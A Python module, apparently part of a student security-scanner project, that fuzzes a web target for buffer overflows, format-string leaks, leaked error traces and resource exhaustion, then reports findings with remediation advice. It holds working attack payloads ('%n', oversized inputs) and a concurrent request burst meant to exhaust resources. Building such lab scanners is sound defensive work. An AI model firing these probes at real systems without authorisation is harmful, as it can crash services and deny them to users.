"""Attaques bas niveau du Membre 5, codees avec les modules natifs uniquement
(socket, urllib, threading, time) : Buffer Overflow / Format String, et
Mishandling of Exceptional Conditions / Resource Exhaustion (OWASP A10).

Point d'entree : run(...), retourne une liste de findings.
"""

import re
import socket
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

AUTHOR = "Membre 5"
OVERFLOW_SIZES = [64, 128, 256, 512, 1024, 4096]
FORMAT_PAYLOADS = ["%x.%x.%x.%x.%x", "%s%s%s%s%s%s%s%s", "%n%n%n"]
BOUNDARY_INPUTS = ["", "abc", "0", "\x00", "-2147483648"]

REM_BOF = "Borner la taille des entrees ; protections compilateur (canaris, ASLR, DEP/NX)."
REM_FMT = "Ne jamais utiliser une entree comme chaine de format ; activer -Wformat-security."
REM_EXC = "Pages d'erreur generiques ; ne jamais exposer de trace technique au client."
REM_DOS = "Borner les entrees, limiter le debit et imposer des quotas/timeouts."


def _get(url, timeout=5):
    req = urllib.request.Request(url, headers={"User-Agent": "AttackSim/M5"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.getcode(), r.read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "ignore") if e.fp else ""
    except (urllib.error.URLError, socket.timeout, OSError):
        return None, ""


def _url(base, path, param, value):
    return f"{base.rstrip('/')}{path}?{urllib.parse.urlencode({param: value})}"


def _finding(name, owasp, target, severity, payload, proof, remediation):
    return {"author": AUTHOR, "attack_name": name, "owasp_category": owasp, "target": target,
            "status": "VULNERABLE", "severity": severity, "payload": payload,
            "proof": proof, "remediation": remediation}


def _targets(crawl):
    targets = []
    if crawl:
        for e in crawl.get("url_params", []):
            for param in e.get("params", []):
                targets.append((e.get("path", "/"), param))
    if not targets:
        targets = [("/echo", "input"), ("/search", "q")]
    seen = set()
    return [t for t in targets if not (t in seen or seen.add(t))]


def _stack_leak(body):
    hexes = re.findall(r"\b[0-9a-f]{8}\b", (body or "").lower())
    return ".".join(hexes[:5]) if len(hexes) >= 3 else None


def _fuzz_socket(host, port, size=8192):
    payload = ("GET /" + "A" * size + " HTTP/1.1\r\nHost: " + host + "\r\n\r\n").encode()
    try:
        with socket.create_connection((host, port), timeout=5) as sock:
            sock.sendall(payload)
            sock.settimeout(5)
            try:
                data = sock.recv(256)
            except socket.timeout:
                data = b""
        if not data:
            return [_finding("Buffer Overflow (socket TCP)", "Buffer Overflow (CWE-120)",
                             f"{host}:{port}", "MEDIUM", f"GET /AAAA... ({size} octets)",
                             "Connexion coupee sans reponse sur requete surdimensionnee.", REM_BOF)]
    except OSError:
        pass
    return []


def attack_buffer_overflow(base, crawl, log, stop_event):
    findings = []
    p = urllib.parse.urlparse(base if "://" in base else "http://" + base)
    host, port = p.hostname or "127.0.0.1", p.port or 80

    for path, param in _targets(crawl):
        if stop_event and stop_event.is_set():
            break
        target = f"{base.rstrip('/')}{path}?{param}="

        base_status, _ = _get(_url(base, path, param, "1"))
        if base_status and base_status >= 500:
            continue  # endpoint deja casse sur entree normale -> attaque 2

        offset, saw_ok = None, False
        for size in OVERFLOW_SIZES:
            status, _ = _get(_url(base, path, param, "A" * size))
            log(f"[BOF] {path}?{param}='A'*{size} -> {status}")
            if status is None or status >= 500:
                if saw_ok:
                    offset = size
                break
            saw_ok = True
        if offset:
            findings.append(_finding("Buffer Overflow (Stack Fuzzing)", "Buffer Overflow (CWE-120)",
                                     target, "HIGH", f"{param}=AAAA... ({offset} octets)",
                                     f"Crash HTTP 500 a {offset} octets alors que les tailles inferieures passaient.",
                                     REM_BOF))

        for payload in FORMAT_PAYLOADS:
            status, body = _get(_url(base, path, param, payload))
            leak = _stack_leak(body)
            log(f"[FMT] {path}?{param}={payload} -> {status} leak={bool(leak)}")
            if leak:
                findings.append(_finding("Format String (fuite memoire)", "Format String (CWE-134)",
                                         target, "HIGH", f"{param}={payload}",
                                         f"Fuite d'adresses de la pile : {leak}", REM_FMT))
                break
            if status and status >= 500:
                ctrl, _ = _get(_url(base, path, param, "Z" * len(payload)))
                if ctrl is None or ctrl < 500:
                    findings.append(_finding("Format String (crash)", "Format String (CWE-134)",
                                             target, "MEDIUM", f"{param}={payload}",
                                             f"Crash HTTP {status} sur le format, mais pas sur une chaine temoin.",
                                             REM_FMT))
                    break

    if not (stop_event and stop_event.is_set()):
        findings += _fuzz_socket(host, port)
    return findings


def attack_exceptional_conditions(base, crawl, log, stop_event):
    findings = []

    for value in BOUNDARY_INPUTS:
        if stop_event and stop_event.is_set():
            break
        status, body = _get(_url(base, "/api/compute", "value", value))
        trace = "Traceback" in body
        log(f"[EXC] /api/compute?value={value!r} -> {status} trace={trace}")
        if trace and status and status >= 500:
            findings.append(_finding("Mishandling of Exceptional Conditions",
                                     "A10:2025 - Exceptional Conditions (CWE-209)",
                                     f"{base.rstrip('/')}/api/compute?value=", "MEDIUM",
                                     f"value={value!r}",
                                     "La reponse d'erreur expose une trace technique (Traceback).", REM_EXC))
            break

    if stop_event and stop_event.is_set():
        return findings

    t0 = time.perf_counter()
    status, _ = _get(_url(base, "/api/alloc", "n", "5000000"), timeout=10)
    elapsed = time.perf_counter() - t0
    log(f"[DOS] /api/alloc?n=5000000 -> {status} en {elapsed:.2f}s")
    if status == 200:
        findings.append(_finding("Resource Exhaustion (entree non bornee)",
                                 "A10:2025 - Resource Exhaustion (CWE-400)",
                                 f"{base.rstrip('/')}/api/alloc?n=", "HIGH", "n=5000000",
                                 f"Allocation massive acceptee sans borne (200 en {elapsed:.2f}s).", REM_DOS))

    if not (stop_event and stop_event.is_set()):
        findings += _burst(base, log, stop_event)
    return findings


def _burst(base, log, stop_event, workers=20):
    results, lock = [], threading.Lock()

    def worker():
        if stop_event and stop_event.is_set():
            return
        status, _ = _get(_url(base, "/api/alloc", "n", "1000000"), timeout=8)
        with lock:
            results.append(status)

    threads = [threading.Thread(target=worker) for _ in range(workers)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()

    failures = sum(1 for s in results if s is None or (s or 0) >= 500)
    log(f"[DOS] rafale {workers} requetes -> {failures} echec(s)")
    if failures:
        return [_finding("Resource Exhaustion (rafale concurrente)",
                         "A10:2025 - Resource Exhaustion (CWE-400)",
                         f"{base.rstrip('/')}/api/alloc?n=", "MEDIUM",
                         f"{workers} requetes concurrentes",
                         f"{failures}/{workers} requetes en echec sous charge.", REM_DOS)]
    return []


def run(target="http://127.0.0.1:5000", crawl=None, crawl_map=None,
        stop_event=None, log_callback=None, progress_callback=None, **kwargs):
    log = log_callback or (lambda m: None)
    progress = progress_callback or (lambda v: None)
    crawl = crawl or crawl_map

    log("[M5] Attaques bas niveau en cours.")
    findings = []
    progress(10)
    findings += attack_buffer_overflow(target, crawl, log, stop_event)
    progress(60)
    if not (stop_event and stop_event.is_set()):
        findings += attack_exceptional_conditions(target, crawl, log, stop_event)
    progress(100)
    log(f"[M5] Termine : {len(findings)} faille(s).")
    return findings
